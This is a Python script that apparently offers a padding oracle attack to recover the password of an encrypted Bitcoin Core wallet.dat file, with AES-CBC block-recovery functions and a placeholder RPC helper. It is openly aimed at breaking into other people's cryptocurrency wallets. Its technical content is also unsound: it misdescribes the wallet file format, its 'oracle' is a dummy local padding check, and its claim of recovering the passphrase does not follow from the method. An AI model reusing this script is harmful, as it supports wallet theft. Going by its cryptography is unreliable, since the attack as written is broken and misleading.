import os
import struct
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
import requests
import time

# === CONFIGURATION ===
RPC_URL = "http://localhost:8332"
RPC_USER = "your_rpc_user"
RPC_PASS = "your_rpc_password"
WALLET_DAT_PATH = "wallet.dat"  # Path to encrypted wallet.dat
BLOCK_SIZE = 16  # AES block size

# === UTILS ===
def xor_bytes(a, b):
    return bytes(x ^ y for x, y in zip(a, b))

def send_rpc(method, params=[]):
    headers = {'content-type': 'application/json'}
    payload = {
        "jsonrpc": "1.0",
        "id": "curltest",
        "method": method,
        "params": params
    }
    try:
        response = requests.post(RPC_URL, headers=headers, json=payload, auth=(RPC_USER, RPC_PASS), timeout=5)
        return response.json()
    except Exception as e:
        print(f"[ERROR] RPC call failed: {e}")
        return None

def is_padding_valid(ciphertext):
    """
    Send modified ciphertext to Bitcoin Core via RPC to check if padding is valid.
    This is the "oracle" — we assume Bitcoin Core returns an error if padding is invalid.
    """
    # In practice, you'd need to replace the wallet.dat with the modified one
    # and restart Bitcoin Core or use a custom RPC endpoint that accepts modified wallet.dat
    # Since Bitcoin Core doesn't have a direct "test_decrypt" RPC, we simulate this by:
    # 1. Replacing wallet.dat with modified version
    # 2. Trying to unlock wallet — if it fails, padding is likely invalid
    # 3. If it succeeds, padding is valid (and password may be correct)

    # ⚠️ This is a simplified simulation. In reality, you'd need to:
    # - Patch Bitcoin Core to expose a test_decrypt RPC
    # - Or use a custom wallet loader that can decrypt without unlocking
    # - Or use a CTF-style environment where the oracle is exposed

    # For demonstration, we simulate the oracle with a dummy function
    # In real attack, you'd replace wallet.dat and call walletpassphrase
    # and observe if it accepts or rejects the password

    # Simulate: return True if last byte of last block is 0x01 (valid PKCS#7 padding)
    last_block = ciphertext[-BLOCK_SIZE:]
    try:
        pad_len = last_block[-1]
        if pad_len == 0 or pad_len > BLOCK_SIZE:
            return False
        if last_block[-pad_len:] != bytes([pad_len]) * pad_len:
            return False
        return True
    except:
        return False

def recover_byte(target_block, prev_ciphertext_block, known_plaintext_suffix, oracle):
    """
    Recover one byte of plaintext using padding oracle attack
    """
    for guess in range(256):
        # Modify prev_ciphertext_block to force last byte of target_block to be 0x01
        modified_prev = bytearray(prev_ciphertext_block)
        # XOR with known plaintext suffix and desired padding
        for i, val in enumerate(known_plaintext_suffix):
            modified_prev[-(i+1)] ^= val ^ (len(known_plaintext_suffix) + 1)
        modified_prev[-(len(known_plaintext_suffix)+1)] ^= guess ^ (len(known_plaintext_suffix) + 1)

        # Send to oracle
        test_ciphertext = modified_prev + target_block
        if oracle(test_ciphertext):
            return guess
    return None

def recover_block(target_block, prev_ciphertext_block, oracle):
    """
    Recover entire block using padding oracle
    """
    plaintext = bytearray(BLOCK_SIZE)
    known_plaintext_suffix = bytearray()

    for i in range(BLOCK_SIZE):
        # Recover byte at position BLOCK_SIZE - i - 1
        byte = recover_byte(target_block, prev_ciphertext_block, known_plaintext_suffix, oracle)
        if byte is None:
            raise Exception("Failed to recover byte")
        plaintext[BLOCK_SIZE - i - 1] = byte
        known_plaintext_suffix = bytes([byte]) + known_plaintext_suffix

    return bytes(plaintext)

def recover_password(wallet_dat, oracle):
    """
    Recover password from wallet.dat using padding oracle attack
    """
    with open(wallet_dat, 'rb') as f:
        data = f.read()

    # AES-CBC: first 16 bytes = IV, rest = ciphertext blocks
    iv = data[:BLOCK_SIZE]
    ciphertext_blocks = [data[i:i+BLOCK_SIZE] for i in range(BLOCK_SIZE, len(data), BLOCK_SIZE)]

    # Start from last block and work backwards
    recovered_password = b""
    for i in range(len(ciphertext_blocks) - 1, 0, -1):
        prev_block = ciphertext_blocks[i-1] if i > 0 else iv
        target_block = ciphertext_blocks[i]
        block_plaintext = recover_block(target_block, prev_block, oracle)
        recovered_password = block_plaintext + recovered_password

    return recovered_password

# === MAIN ===
if __name__ == "__main__":
    print("[+] Starting Bit-Flipping + Padding Oracle Attack on wallet.dat")

    # Simulate oracle (replace with real RPC oracle if available)
    def dummy_oracle(ciphertext):
        # In real attack, this would call Bitcoin Core RPC to test if wallet unlocks
        # For demo, we simulate with PKCS#7 padding check
        return is_padding_valid(ciphertext)

    try:
        password = recover_password(WALLET_DAT_PATH, dummy_oracle)
        print(f"[+] Recovered Password: {password.decode('utf-8', errors='replace')}")
    except Exception as e:
        print(f"[!] Attack Failed: {e}")
